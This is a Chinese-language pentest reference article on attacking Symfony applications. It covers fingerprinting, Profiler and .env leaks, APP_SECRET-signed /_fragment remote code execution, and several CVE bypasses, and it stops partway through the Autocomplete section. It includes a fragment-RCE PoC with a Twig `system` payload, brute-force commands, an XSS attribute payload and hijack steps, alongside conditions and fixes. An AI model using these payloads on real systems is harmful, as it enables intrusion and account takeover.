---
attack_surface: [配置缺陷, 认证/授权绕过, 注入类]
impact: [远程代码执行, 权限提升, 身份伪造, 信息泄露]
risk_level: 高
prerequisites:
  - PHP 与 Symfony 框架基础（路由、控制器、服务容器、Twig）
  - HTTP 请求解析、SAPI 与反向代理行为基础
  - HMAC 与哈希签名概念
related_techniques:
  - secret-fragment-rce
  - path-info-bypass
  - http-method-authorization-bypass
  - session-fixation
  - php-deserialization
  - open-redirect
  - xss
  - debug-endpoint-exposure
difficulty: 中级
tools:
  - curl
  - nuclei
  - phpggc
  - symfony-secret-bruteforce
  - ambionics/symfony-exploits
  - sf-encoder
---

# Symfony — PHP 框架攻击面与高危漏洞利用

> 关联文档：[Deserialization](../../User%20input/Structured%20objects/Deserialization/README.md) · [IDOR](../../Other%20Helpful%20Vulnerabilities/IDOR/README.md) · [NodeJS Express](../NodeJS%20Express/README.md) · [Flask](../Flask/README.md)

---

# 0x01 原理与分类

## 1.0 TL;DR

- **这是什么**：Symfony 是 PHP 生态中使用最广的框架之一，企业、电商与 CMS 目标中常见；Drupal、Shopware、Ibexa、OroCRM 等都内嵌 Symfony 组件。
- **攻击链怎么走**：先按响应头、Cookie、`/vendor` 源码与专属路由确认 Symfony 与版本，再找调试面（`/_profiler`、`/_wdt`、`.env`）；拿到 32 字符 `APP_SECRET` 后对 `/_fragment` 的完整 URL 计算 HMAC-SHA256（Base64），通过 `_path` 指定 `_controller` 调用任意函数/方法；旁路是 PATH_INFO、HEAD 方法属性、运行时 argv、Windows Process、UX 组件与反序列化等框架级缺陷。
- **本文特有的名词**：`APP_SECRET`（应用签名密钥）、`/_fragment`（ESI/HInclude 片段渲染入口）、`/_profiler`（Profiler 与调试工具栏）、`X-Debug-Token`（调试请求令牌）、`LiveComponent`（UX 有状态组件）、`EntitySearchUtil`（UX Autocomplete 的实体搜索工具）、`symfony.txt`（框架指纹词表）。

## 1.1 攻击面

Symfony 的攻击面分布在框架的多个默认组件上；同一个入口在不同配置下可能只暴露信息，也可能直接导致代码执行。

| 层 | 组件 / 入口 | 典型失效 |
|---|---|---|
| 调试与配置 | `/_profiler`、`/_wdt`、`.env`、`composer.json`、`/vendor` | Profiler 暴露请求与配置，`.env` 泄露 `APP_SECRET`、数据库与云凭据 |
| 片段渲染 | `/_fragment` | 已知 `APP_SECRET` 后可签名并调用 `_controller` 指定的函数/方法，直接执行代码 |
| 路由与请求解析 | PATH_INFO、HEAD、查询串、URI 重定向 | 访问控制按路径前缀失效，方法级属性被跳过，运行时环境被覆盖 |
| 进程执行 | `Process` 组件（Windows） | 工作目录可写导致可执行文件劫持，参数转义缺陷导致路径改写 |
| 前端组件 | UX Twig Component、LiveComponent、Autocomplete | 属性注入 XSS、HMAC 校验和跨组件重放、LIKE 通配符信息暴露 |
| 会话与序列化 | 认证 guard、`unserialize()`、`phar://` | 会话固定接管账号，Symfony 1 gadget 链命令执行 |

## 1.2 分类依据

按根因归类，不按 CVE 编号归类：同一根因可以对应多个公告，同一公告也可能横跨侦察与利用两节。

| 根因 | 承载小节 | 代表问题 |
|---|---|---|
| 配置缺陷与信息泄露 | 0x03、0x04 | Profiler 公开、`.env` 可下载、弱或泄露的 `APP_SECRET` |
| 认证 / 授权绕过 | 0x05 | PATH_INFO 归一化、HEAD 跳过方法级属性、会话固定 |
| 请求解析与输入校验 | 0x06 | argv 覆盖 `APP_ENV` / `APP_DEBUG`、URI 校验与开放重定向 |
| 命令 / 进程执行 | 0x07 | Windows `Process` 工作目录劫持、MSYS2 参数改写 |
| 前端组件与模板注入 | 0x08 | UX 属性注入、Twig CodeExtension XSS、LiveComponent 重放、Autocomplete oracle |
| 反序列化与本地执行面 | 0x09 | Symfony 1 gadget 链、暴露的 `bin/console` |

版本时间线（以官方 releases 页 2026-12 数据为准）：生态中大量应用仍运行 **5.4 LTS**；该分支已进入 security-fixes-only，bug 修复止于 **2024-11**，安全修复持续到 **2029-02**；**6.4 LTS** 的安全修复止于 **2027-11**；**7.4 LTS** 于 **2025-11** 发布，bug 修复至 **2028-11**、安全修复至 **2029-11**。2024–2026 的许多公告只在 micro 版本中修复，因此必须核对精确的 patch level，不能只看主版本。

---

# 0x02 检测 / 前置条件

## 2.1 侦察与指纹

单一响应头或 Cookie 只能作为线索，不能单独证明版本；把源码泄露、专属路由与错误页信息合起来看，才能确定测试面。

- **响应头**：`X-Powered-By: Symfony`、`X-Debug-Token`、`X-Debug-Token-Link`。
- **Cookie**：`sf_redirect`、`sf_session`、`MOCKSESSID`。
- **源码泄露**：`composer.json`、`composer.lock`、`/vendor/...` 常直接给出精确版本：

```bash
curl -s https://target/vendor/composer/installed.json | jq '.[] | select(.name|test("symfony/")) | .name,.version'
```

- **Symfony 专属路由**：
  - `/_profiler`（Profiler 与调试工具栏）
  - `/_wdt/<token>`（Web Debug Toolbar）
  - `/_error/{code}.{_format}`（美化错误页）
  - `/app_dev.php`、`/config.php`、`/config_dev.php`（4.0 之前的开发前端控制器）
- **词表**：Wappalyzer、BuiltWith 或 ffuf/feroxbuster 的 `symfony.txt`，重点看 `/_fragment`、`/_profiler`、`.env`、`.htaccess`。

敏感文件与端点：

| 路径 | 关注点 |
|---|---|
| `/.env`、`/.env.local`、`/.env.prod` | 常见部署错误 → 泄露 `APP_SECRET`、数据库凭据、SMTP、AWS 密钥 |
| `/.git`、`.svn`、`.hg` | 源码泄露 → 凭据与业务逻辑 |
| `/var/log/*.log`、`/log/dev.log` | Web 根目录配置错误 → 堆栈信息暴露 |
| `/_profiler` | 完整请求历史、配置、服务容器、**APP_SECRET**（≤ 3.4） |
| `/_fragment` | ESI/HInclude 使用的入口；知道 `APP_SECRET` 后可滥用 |
| `/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php`、`/vendor/phpunit/phpunit/phpunit` | `eval-stdin.php` 是 CVE-2017-9841 的执行点（PHPUnit < 4.8.28、5.x < 5.6.3）；`phpunit` CLI 入口可确认组件存在，版本以 `composer.lock`/`installed.json` 为准 |
| `/index.php/_error/{code}` | 指纹识别，有时泄露异常堆栈 |

`CVE-2017-9841` 的利用点是 `/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php`：向该路径 POST 以 `<?php ` 开头的 body，`eval-stdin.php` 会执行其中的 PHP。`/vendor/phpunit/phpunit/phpunit` 是 PHPUnit 的 CLI 入口，可访问时只能确认组件存在（版本以 `composer.lock`/`installed.json` 为准），不是该 CVE 的执行点。

`/_profiler` 泄露 `APP_SECRET` 的版本标注为 ≤ 3.4，属于旧版本行为；在新版本上更常见的是 Profiler collector 与配置数据泄露。命中任一目录或端点后，先取回 `composer.lock` 或 `installed.json` 核对版本，再判断后续技术是否适用。

## 2.2 前置条件与限制

| 技术 | 需要 | 限制 / 失败点 |
|---|---|---|
| Profiler token 枚举 | Profiler 启用且可从外部访问 | 受限 Profiler 会同时拒绝搜索页与 token URL；一个 token 不代表能看其他 profile |
| secret-fragment RCE | 已知 32 字符 `APP_SECRET`；`/_fragment` 可用；`_path` 能指定可调用的 controller/function | HMAC 必须覆盖完整 URL（不是只覆盖 query string）；`_controller` 必须能解析为可调用目标；反向代理场景要用内部 URL |
| 弱 `APP_SECRET` 爆破 | 可验证的响应差异；合适的字典与字符集 | 速率限制、锁定、网络延迟；无 oracle 时无法确认命中 |
| PATH_INFO 绕过 | 请求中的 PATH_INFO 能到达 Symfony 前端控制器；版本低于 5.4.50 / 6.4.29 / 7.3.7 | Web 服务器或代理可能直接归一化、拒绝或不应答；受保护路由必须按路径前缀判断 |
| HEAD 方法属性绕过 | Symfony 7.4 或 8.0 的受影响构建；控制器使用方法级属性 | HEAD 无响应体；Web 服务器可能自行应答 HEAD 而不进入控制器 |
| 会话固定 | 认证 guard 在登录后复用已有 session ID；攻击者能预置受害者 Cookie | 需存在 Cookie 注入或等价通道；仅设置自己浏览器的 Cookie 不构成攻击 |
| Runtime argv 注入 | `register_argc_argv=On`；运行时从 argv 解析查询串；受影响版本 | 命中 Nuclei 模板后仍需人工确认 phpinfo 或环境变化 |
| 开放重定向 | 应用把用户输入交给重定向响应；受影响版本 | 严格白名单或仅允许相对路径时失败 |
| Windows Process 劫持 | Windows；当前工作目录可写；应用调用 `Process` 准备命令行参数 | 非 Windows 不受影响；`Process` 在准备参数时会调用 CWD 中的 `cmd.exe`；升级后使用 `cmd.exe` 绝对路径 |
| MSYS2 参数改写 | Windows 且 PHP 从 MSYS2 / Git-Bash / mingw 运行；受影响版本 | 非 Windows 不受影响；需要能影响 `Process` 参数 |
| UX 属性注入 | `ux-twig-component` / `ux-live-component` < 2.25.1；用户可定义组件属性 | 输出已转义或 CSP 禁止内联脚本时失败 |
| Twig CodeExtension XSS | 生产环境显式使用 `CodeExtension`；用户输入进入 `abbr_class`/`abbr_method`/`format_args`/`format_file` 等过滤器 | 仅开发环境使用不受影响；升级后输出被转义；不是 sandbox 绕过 |
| LiveComponent 重放 | 受影响版本；存在可写源 prop 与安全相关目标 prop；prop 键匹配 | 改动值会使校验和失败；目标组件 / 槽位必须存在 |
| Autocomplete oracle | 公开的 Autocomplete 实体端点；`searchable_fields` 含敏感属性（默认覆盖实体所有属性） | 默认 `security => false`；需要响应或计数可观察；不是 SQL 注入 |
| Symfony 1 gadget | 遗留 Symfony 1 应用；存在 `unserialize()` 或 `phar://` 触发点 | 仅上传文件不会自动执行；需要类自动加载与反序列化入口 |
| 暴露的 Console | `bin/console` 可从 Web 侧执行或存在本地 CLI 入口 | php-fpm 通常不直接服务 `bin/console`；需要文件写权限与可执行环境 |

---

# 0x03 调试面与信息泄露

## 3.1 Profiler token 追踪与枚举

### 3.1.1 机制

公开的 Symfony Profiler 会收集 API 请求，即使 HTML 中没有出现调试工具栏。检查 API 响应中的 `X-Debug-Token-Link` 或 `X-Debug-Token`，然后请求对应的 `/_profiler/<token>`，查看 request、routing、log 与 security collector 是否暴露应用自身收集的敏感数据。

如果 `/_profiler` 对外公开，其搜索视图可以枚举其他请求的 token；找到一个 token 本身并不证明能访问其他 profile。受限的 Profiler 应同时拒绝搜索页和 token URL（参考资料 [8]）。

### 3.1.2 怎么用

```bash
curl -i -H 'Accept: application/json' https://target/api/example
curl -i https://target/_profiler/KNOWN_TOKEN
```

先从任意 API 响应取 `X-Debug-Token` 或 `X-Debug-Token-Link`，再访问对应 profile。若响应没有 token 头，检查 `/_profiler` 搜索页是否公开，以及错误页、重定向或静态资源响应是否带 token。

### 3.1.3 条件与失败场景

- Profiler 必须启用且可从测试侧访问；生产环境通常关闭，或由 `access_control` 限制。
- `X-Debug-Token` 只出现在 Profiler 注入的响应中；API 返回 JSON 时也可能被注入，但并非所有路由都有。
- 搜索页可枚举 token 不等于可读取任意 profile；部分 collector 需要额外权限或只在 debug 模式记录。
- 找到 token 后访问 `/_profiler/<token>` 可能返回 404、403 或跳转；以实际 profile 页面是否返回 collector 数据为准。
- 不要把 Profiler 与 Web 服务器级别的调试端点混为一谈；后者不经过 Symfony，token 机制不适用。

---

# 0x04 APP_SECRET 泄露与 /_fragment RCE

## 4.1 secret-fragment RCE（`/_fragment` 签名滥用）

### 4.1.1 机制

`/_fragment` 是 Symfony 的 ESI/HInclude 片段入口。`FragmentListener` 把 `_path` 解析成请求属性，其中 `_controller` 可指定任意可调用（函数或类方法）；因此只要知道 `secret`（`APP_SECRET`）并能对完整 URL 正确签名，就能调用 `system()`、`phpinfo()` 或 `Symfony\Component\Yaml\Inline::parse` 等进入代码执行。该问题没有 CVE 编号；Ambionics 文章把它归为弱/泄露 secret 的配置问题，并列出更早的 fragment 漏洞 CVE-2012-6432、CVE-2014-5245、CVE-2015-4050。Symfony 4+ 默认生成随机 secret 并禁用 `/_fragment`，但旧应用、启用 ESI/HInclude 的应用或 secret 泄露的目标仍可能中招（参考资料 [1]）。

`UriSigner` 对去掉 `_hash` 后的完整 URL 计算 `base64_encode(hash_hmac('sha256', $uri, $secret, true))`，参数名是 `_hash`，不是 `_token`；查询参数需按 `ksort` 排序后用 `http_build_query` 重建。

### 4.1.2 怎么用

```python
# PoC – requires the secret
import hmac, hashlib, requests, urllib.parse as u
secret = bytes.fromhex('deadbeef…')
payload = "{{['id']|filter('system')}}"   # RCE in Twig
query = {
    'template': '@app/404.html.twig',
    'filter': 'raw',
    '_format': 'html',
    '_locale': 'en',
    'globals[cmd]': 'id'
}
qs = u.urlencode(query, doseq=True)
token = hmac.new(secret, qs.encode(), hashlib.sha256).hexdigest()
r = requests.get(f"https://target/_fragment?{qs}&_token={token}")
print(r.text)
```

> **注意**：上面的代码块来自源材料，不能直接用于真实的 `/_fragment`：它定义了 `payload` 却没有使用、`template` 固定为 `@app/404.html.twig`、`secret` 是带省略号的非法 hex；它还使用 `_token`、hexdigest 和 `template`/`filter`/`globals` 参数，却没有设置 `_path` 或 `_controller`，因此不会调用任何控制器。Symfony 的校验参数是 `_hash`，HMAC 覆盖完整 URL 并做 Base64。请按 4.1.1 的签名方式构造 `_path`，或使用 Ambionics 的利用脚本。

### 4.1.3 条件与失败场景

- 需要拿到 `secret`/`APP_SECRET`：来自 `.env`、Profiler/phpinfo、备份文件、源码泄露或弱密钥猜测。
- `/_fragment` 必须启用；Symfony 4+ 默认禁用，启用 ESI/HInclude 或旧应用才有入口。
- `_path` 中的 `_controller` 必须能解析为可调用的函数/方法；不同 Symfony/PHP 版本对 by-reference 参数、函数 vs 方法有限制。
- 签名必须覆盖完整 URL（scheme、host、baseUrl、path 与排序后的 query）；反向代理场景要用内部 URL，协议变化也要重算。
- 修复或缓解后，仅凭 secret 泄露不能断定 RCE，还要确认 `/_fragment` 可达、签名算法与可调用目标。

## 4.2 HMAC 计算（源脚本）与弱 APP_SECRET 爆破

### 4.2.1 机制

`/_fragment` 的 `_hash` 是完整 URL 的 HMAC-SHA256 后做 Base64，不是查询串的十六进制摘要；计算前要移除 `_hash`、对参数 `ksort`、用 `http_build_query` 重建 query。下面的源脚本演示的是 query-string HMAC（hexdigest），与 `/_fragment` 的 `_hash` 格式不同，不能直接拿来打 `/_fragment`。

需要注意 secret 的格式：`bytes.fromhex` 要求合法十六进制；如果 `APP_SECRET` 是普通字符串（Ambionics 示例就是 32 字符 ASCII），应直接对字符串编码，而不是按 hex 解析。`quote_plus(..., safe='=&')` 也会改变 `@`、`/` 等字符的编码，和 `UriSigner` 的 `ksort` + `http_build_query` 不是同一套重建规则。旧版本可能使用 SHA-1，现代版本使用 SHA-256；爆破或签名前先确认算法（Ambionics 原文：「The HMAC's algorithm changed over the years: it was SHA-1 before, and is now SHA-256.」）。

### 4.2.2 怎么用

下面是源脚本，演示 query-string HMAC（hexdigest）；它不是 `/_fragment` 的 `_hash` 计算器。

```bash
python - <<'PY'
import sys, hmac, hashlib, urllib.parse as u
secret = bytes.fromhex(sys.argv[1])
qs     = u.quote_plus(sys.argv[2], safe='=&')
print(hmac.new(secret, qs.encode(), hashlib.sha256).hexdigest())
PY deadbeef… "template=@App/evil&filter=raw&_format=html"
```

```bash
cewl -d3 https://target -w words.txt
symfony-secret-bruteforce.py -w words.txt -c abcdef1234567890 https://target
```

`cewl` 从目标站点抓取词汇生成字典；`symfony-secret-bruteforce.py` 用 `-c` 指定字符集对 `APP_SECRET` 做在线爆破。该脚本不是 Symfony 官方工具，`-c` 按十六进制字符集传入；执行前先确认脚本来源与参数语义。

### 4.2.3 条件与失败场景

- `bytes.fromhex` 只接受偶数长度、合法十六进制字符串；示例中的 `deadbeef…` 是占位，不能直接运行。
- `/_fragment` 的 `_hash` 是 Base64，不是 hexdigest；拿 hexdigest 去请求会 403。
- HMAC 绑定完整 URL；参数顺序、编码、协议/主机变化都要重新计算；反向代理场景用内部 URL。
- 弱 secret 爆破需要 oracle：`/_fragment` 无参数或错误签名返回 403，正确签名但无有效 controller 返回 500（Ambionics 原文）。
- 目标若使用普通字符串 secret，按 hex 解析会直接报错；先确认 secret 的表示形式。

---

# 0x05 授权与认证绕过

## 5.1 PATH_INFO 解析绕过（CVE-2025-64500）

### 5.1.1 机制

HttpFoundation 在归一化 PATH_INFO 时可能丢掉前导 `/`，使假设路径以 `/admin` 等前缀开头的访问控制规则失效。受影响版本低于 5.4.50、6.4.29 与 7.3.7；修复方式是升级 `symfony/http-foundation` 或完整框架到对应补丁级别（参考资料 [5]）。

### 5.1.2 怎么用

快速测试：`curl -H 'PATH_INFO: admin/secret' https://target/index.php`。

完整探测：

```bash
curl -i -H 'PATH_INFO: admin/secret' https://target/index.php
# If it returns protected content without redirect/auth, the Request normalization is vulnerable.
```

`PATH_INFO` 以请求头形式传递并不常见，是否进入 PHP 取决于 SAPI、Web 服务器与反向代理配置。除请求头外，还应测试真实路径形态，例如 `index.php/admin`、`index.php/admin/secret`，以及代理把路径重写进 `PATH_INFO` 的部署。

### 5.1.3 条件与失败场景

- 请求必须到达 Symfony 前端控制器，且 `PATH_INFO` 中的值参与路由或访问控制判断。
- 受保护路由必须依赖路径前缀（如 `/admin`）做授权；如果使用独立防火墙、控制器注解或对象级授权，绕过路径前缀未必有效。
- Web 服务器、代理或 WAF 可能直接归一化、拒绝或返回静态响应，导致测试请求根本到不了框架。
- 成功判据是未认证请求返回受保护内容；如果返回 302 到登录页、401 或 403，则未命中。
- 修复后前导 `/` 不再丢失，同样的请求会被正确匹配到受保护规则；用正常 `GET /admin/secret` 作为对照。
- 通用 HTTP 方法 / 动词授权测试另见 403/401 绕过专题（待建）。

## 5.2 HEAD 跳过方法级属性（CVE-2026-45075）

### 5.2.1 机制

在受影响的 Symfony 7.4 或 8.0 构建上，受 `#[IsGranted(..., methods: ['GET'])]`、`#[IsSignatureValid]` 或 `#[IsCsrfTokenValid]` 保护的控制器，可以把 `HEAD` 当作自身的 `GET` 动作处理，同时跳过方法级检查。修复版本为 7.4.12 与 8.0.12（参考资料 [9]）。

### 5.2.2 怎么用

对同一路由比较未认证的 `GET` 与 `HEAD`：

```bash
curl -i https://target/protected/report
curl -I https://target/protected/report
```

受保护的 `GET` 后跟一个成功的 `HEAD` 是线索；由于 `HEAD` 没有响应体，需用响应头或一个已授权的、可回滚的副作用来确认。要与 Web 服务器直接应答 `HEAD` 的情况区分：后者不会进入控制器，也不代表属性被跳过。

白盒检查：搜索控制器中的 `methods: ['GET']`，并确认对应路由是否能被 `HEAD` 到达。

### 5.2.3 条件与失败场景

- 目标必须是受影响的 7.4 / 8.0 构建；修复版本 7.4.12 / 8.0.12 之后不再成立。
- 控制器必须使用方法级属性限制方法；只做角色检查、不限制 HTTP 方法的控制器不受该缺陷影响。
- 请求必须到达控制器；反向代理或 Web 服务器自行处理 `HEAD` 时，观察到的成功响应可能来自服务器而非应用。
- 上述三个属性未必穷尽所有方法级属性；白盒审计时应检查同类属性。
- 确认副作用时要可回滚，避免用删除、支付等不可逆操作做验证。

## 5.3 会话固定（CVE-2023-46733）

### 5.3.1 机制

`SessionStrategyListener` 在登录成功后并不总是迁移 session：它只在登录用户标识变化时重新生成 session ID。如果用户标识不变、而 token 从 partially-authenticated 变成 fully-authenticated，session ID 不会被重新生成，可能被会话固定利用。该问题记录为 CVE-2023-46733；受影响 >=5.4.21 <5.4.31、>=6.2.7 <6.3.8，修复版本 5.4.31 / 6.3.8（参考资料 [13]）。

### 5.3.2 怎么用

利用需要一条能影响受害者浏览器 Cookie 的通道：

1. 攻击者先获得一个会话 ID，或让目标为其创建一个会话。
2. 通过子域 Cookie 注入、URL 会话、物理接触或其他等价方式，让受害者的浏览器携带该 ID。
3. 受害者在该会话中完成登录。
4. 应用未在登录后重新生成 session ID，攻击者继续使用原 ID 访问账号。

如果只能控制自己浏览器的 Cookie，并不能影响其他用户，不构成会话固定。

### 5.3.3 条件与失败场景

- 受影响版本 >=5.4.21 <5.4.31、>=6.2.7 <6.3.8；修复版本 5.4.31 / 6.3.8（参考资料 [13]）。
- 应用必须在登录成功后复用已有 session ID；已经调用 session 重新生成的应用不受影响。
- 攻击者必须能把固定 ID 送进受害者浏览器；仅预测或枚举 session ID 属于另一类问题。
- 防御核心是登录成功后重新生成会话 ID，并拒绝客户端预置的会话 ID。

---

# 0x06 请求解析与输入注入

## 6.1 运行时 argv 注入（CVE-2024-50340）

### 6.1.1 机制

当 `register_argc_argv=On` 且 PHP 运行在非 CLI 的 Web SAPI（如 Apache mod_php、php-fpm）时，查询串会被 PHP 解析进 `argv`；Symfony Runtime 若从 `argv` 读取 `APP_ENV`/`APP_DEBUG`，攻击者可用特制查询串覆盖环境或调试模式。这会把生产环境切到调试模式，暴露 Profiler、错误堆栈或进一步放大 secret-fragment 一类的入口。修复版本为 5.4.46 / 6.4.14 / 7.1.7，`SymfonyRuntime` 对非 CLI SAPI 忽略 `argv`（参考资料 [6]）。

### 6.1.2 怎么用

先查日志中是否出现 `/?--env=prod` 或类似被接受的参数。ProjectDiscovery 的 Nuclei 模板会测试 `/_profiler/phpinfo?+--env=dev` 并检查是否返回 PHP information 页面；命中后应人工确认暴露是否真实（参考资料 [12]）。

```bash
nuclei -u https://target -t http/cves/2024/CVE-2024-50340.yaml
```

成功时会看到 `phpinfo` 页面或环境切换的证据，而不是只有模板的匹配提示。

### 6.1.3 条件与失败场景

- `register_argc_argv=On` 是前提；常规 Web SAPI（Apache/php-fpm）正是受影响场景，不是 CLI；CLI 的 `argv` 来自命令行，不受该问题影响。
- 运行时必须从 argv 读取查询串；具体部署形态需逐案确认，不能仅凭版本号判定。
- `/_profiler/phpinfo` 必须可达，或目标存在其他可观察的环境差异；否则即使覆盖成功也无法确认。
- Nuclei 命中只代表请求特征匹配，必须在目标上人工复核 phpinfo 页面或 `APP_ENV` / `APP_DEBUG` 的实际变化。
- 修复版本之后不再解析这些参数；同时建议在不需要时关闭 `register_argc_argv`。

## 6.2 URI 校验与开放重定向（CVE-2024-50345）

### 6.2.1 机制

HttpFoundation 对 URI 中特殊字符的校验与浏览器不一致，攻击者可以把重定向目标指向自己的域。修复版本为 5.4.46 / 6.4.14 / 7.1.7（参考资料 [7]）。

### 6.2.2 怎么用

定位所有接受重定向目标的入口：登录、登出、语言切换、OAuth 回调、返回 URL 参数等。对每个入口比较服务端校验与浏览器实际导航结果，重点测试协议相对 URL、反斜杠、用户信息段与控制字符等解析差异。

该缺陷不依赖固定参数名；凡是把用户输入交给重定向响应的位置都要测试。具体可利用字符以对应公告为准。

### 6.2.3 条件与失败场景

- 应用必须把用户可控输入传给重定向响应；只允许站内固定路径的入口不受影响。
- 浏览器必须接受构造出的 URI 并导航到外部域；部分客户端或安全策略会拦截。
- 严格白名单、仅允许相对路径或强制拼接固定前缀时失败。
- 影响包括钓鱼跳转与凭据泄露；若重定向 URL 携带 token，还可能扩大到账号接管。

---

# 0x07 Windows Process 攻击面

## 7.1 工作目录优先搜索劫持（CVE-2024-51736）

### 7.1.1 机制

Windows 上，`Process` 在准备命令行参数时会调用 `cmd.exe`；如果当前工作目录中存在攻击者可写的 `cmd.exe`，它会被优先执行，导致命令劫持。修复方式是在 `Process` 中使用 `cmd.exe` 的绝对路径；受影响版本低于 5.4.46 / 6.4.14 / 7.1.7，修复版本为 5.4.46 / 6.4.14 / 7.1.7（参考资料 [2]）。

### 7.1.2 怎么用

1. 确认目标是 Windows，且当前工作目录或 Web 根目录可写。
2. 找到会调用 `Process` 的功能点（文件解压、文档转换、PDF 生成等）。
3. 把 `cmd.exe` 上传/写入当前工作目录或搜索顺序更靠前的位置。
4. 触发该功能，观察 `Process` 是否执行上传的 `cmd.exe`。

### 7.1.3 条件与失败场景

- 仅 Windows 受影响；Linux 与 macOS 不受该问题影响。
- 当前工作目录（或作为 CWD 的 Web 根目录）可写；权限受限或只读时失败。
- 应用必须调用 `Process`；`Process` 在准备命令行参数时会调用 `cmd.exe`。
- 修复版本使用 `cmd.exe` 的绝对路径；升级后同样的上传不再劫持。
- 检测关注 Web 根目录/工作目录中出现的 `cmd.exe`，以及 PHP 进程拉起的异常子进程。

## 7.2 MSYS2 / Git-Bash 参数改写（CVE-2026-24739）

### 7.2.1 机制

在 Windows 上从 MSYS2（Git-Bash、mingw）运行 PHP 时，`Process` 未能正确引用 `=`，导致路径被改写；`rmdir`、`del` 等破坏性命令可能命中非预期目录。受影响版本低于 5.4.51、6.4.33、7.3.11、7.4.5 与 8.0.5（参考资料 [4]）。

### 7.2.2 怎么用

如果能上传 PHP 脚本，或影响调用 `Process` 的 Composer / CLI helper，可以构造包含 `=` 的参数（例如 `E:/=tmp/delete`）触发路径重写。

### 7.2.3 条件与失败场景

- 仅 Windows 且 PHP 从 MSYS2 / Git-Bash / mingw 环境运行成立；原生 Windows 或 Linux 不受影响。
- 需要能影响传给 `Process` 的参数，或能控制调用 `Process` 的脚本。
- 破坏性命令（`rmdir`、`del`）必须被执行；只触发路径改写而没有后续文件操作时影响有限。
- 完整命令构造需在实验环境验证；修复版本之后不再发生参数改写。
- 防御上优先升级；无法立即升级时，用 `open_basedir` / `disable_functions` 做纵深防御。

---

# 0x08 前端组件与模板注入

## 8.1 UX 属性注入（CVE-2025-47946）

### 8.1.1 机制

`symfony/ux-twig-component` 与 `symfony/ux-live-component` 在 **2.25.1** 之前渲染 `{{ attributes }}` 时未转义，导致属性注入 / XSS。如果应用允许用户定义组件属性（管理后台 CMS、邮件模板等），可以进一步串联到脚本注入（参考资料 [3]）。

### 8.1.2 怎么用

手工利用时，把 JS 放进传给自定义组件的属性值，并触发渲染：

```twig
{# attacker-controlled attribute value #}
<live:button {{ attributes|merge({'onclick':'alert(1)'}) }} />
```

如果渲染结果把属性原样输出，`onclick` 就会生效。该示例展示的是模板侧合并；真实链路需要确认攻击者输入能进入某个组件属性值。

### 8.1.3 条件与失败场景

- 版本必须低于 2.25.1；升级到 2.25.1+ 后属性会被转义。
- 应用必须允许用户控制组件属性；固定写死的属性不受影响。
- 输出上下文必须是 HTML 属性；如果值经过二次转义或被放入文本节点，注入失败。
- CSP 禁止内联事件处理器时，`onclick` 一类 payload 可能被浏览器拦截。
- 两个包都要升级；只升级其中一个可能仍留有入口。

## 8.2 Twig CodeExtension 过滤器 XSS（CVE-2023-46734）

### 8.2.1 机制

Symfony Twig Bridge 的 `CodeExtension` 中部分过滤器（`abbr_class`、`abbr_method`、`format_args`、`format_file` 等）声明 `is_safe=html`，但没有确保输入已转义。若生产环境显式使用该扩展并把用户可控值送进这些过滤器，输出可注入 HTML/JS。`CodeExtension` 是内部调试用扩展，默认只应在开发环境使用；这不是 Twig sandbox 绕过，与 `nl2br` 无关。受影响 `symfony/twig-bridge`：>=2.0.0 <4.4.51、>=5.0.0 <5.4.31、>=6.0.0 <6.3.8；修复版本 4.4.51 / 5.4.31 / 6.3.8（参考资料 [14]）。

### 8.2.2 怎么用

确认应用是否在生产环境注册/使用了 `CodeExtension`，以及是否有用户可控值进入上述过滤器；构造包含 HTML 标签的值，观察输出是否原样出现在响应中。该扩展默认不应出现在生产环境；若出现，优先移除。具体可注入字符以公告为准（参考资料 [14]）。

### 8.2.3 条件与失败场景

- 生产环境显式使用 `CodeExtension` 且用户输入到达受影响过滤器时成立；仅开发环境使用不受影响。
- 受影响 `symfony/twig-bridge` 版本 >=2.0.0 <4.4.51、>=5.0.0 <5.4.31、>=6.0.0 <6.3.8；修复版本 4.4.51 / 5.4.31 / 6.3.8（参考资料 [14]）。
- 不是 sandbox 绕过；sandbox 是否开启与该 CVE 无关。
- 输出上下文为 HTML 且未再次转义时才会执行；CSP 可降低影响。
- 防御：升级 twig-bridge；生产环境不要启用 `CodeExtension`；对用户输入做上下文转义。

## 8.3 LiveComponent 校验和重放（CVE-2026-49212）

### 8.3.1 机制

在受影响的 `symfony/ux-live-component` 版本中，受 HMAC 保护的只读 `LiveProp` 在签名时没有绑定组件名，也没有绑定 blob 属于 `props` 还是 `propsFromParent`。攻击者可以从一个自己可选择值的组件中捕获合法的签名 props blob，然后把**未修改的值和校验和**重放到另一个组件，或同一组件的另一个槽位（prop 键需匹配）。

如果只读 prop 发生状态变化，就确认了跨组件或跨槽位的授权混淆；修改值本身仍应导致校验和失败。利用需要应用存在合适的可写源 prop 与安全相关的目标 prop；HMAC 也没有绑定请求上下文。受影响版本 >=2.8.0 <2.36.0、>=3.0.0 <3.1.0；修复版本 2.36.0 与 3.1.0（参考资料 [10]）。

### 8.3.2 怎么用

1. 找一个允许攻击者写入、且会生成 HMAC 校验和的 `LiveProp`。
2. 捕获该组件的合法 props blob 与校验和。
3. 找一个目标组件或 `propsFromParent` 槽位，其 prop 键与源 blob 匹配，且包含安全相关的只读 prop。
4. 原样重放未修改的值与校验和。
5. 观察目标只读 prop 是否被写入；若发生状态变化，即确认跨组件 / 跨槽位混淆。

### 8.3.3 条件与失败场景

- 受影响版本必须存在组件名与槽位绑定的缺失；修复版本 2.36.0 / 3.1.0 之后校验和绑定上下文，重放失败。
- prop 键必须匹配；目标组件不接受同名 prop 时无法重放。
- 修改值会破坏 HMAC，必须原样重放；这也限制了可利用的目标状态。
- 目标只读 prop 必须具有安全相关性；只影响展示文案的重放价值有限。
- 受影响版本 >=2.8.0 <2.36.0、>=3.0.0 <3.1.0；修复版本 2.36.0 / 3.1.0；修复后校验和绑定组件名、槽位与请求上下文。

## 8.4 UX Autocomplete 通配符 oracle（CVE-2026-49211）

### 8.4.1 机制

对于暴露的 Symfony UX Autocomplete 实体端点，可以在搜索框中比较普通查询与包含 `%`、`_`、`\` 的查询。受影响的 `EntitySearchUtil` 把这三个 SQL `LIKE` 通配符作为绑定值传入而未转义，因此 `%` 可能返回更大的结果集，`_` 可以探测单个字符位置，`\` 是 LIKE 的转义字符、未转义时会改变匹配语义。这是匹配与数据暴露问题，不是 SQL 注入。受影响版本 >=2.2.0 <2.36.0、>=3.0.0 <3.1.0；修复版本 2.36.0 与 3.1.0（参考资料 [11]）。

### 8.4.2 怎么用

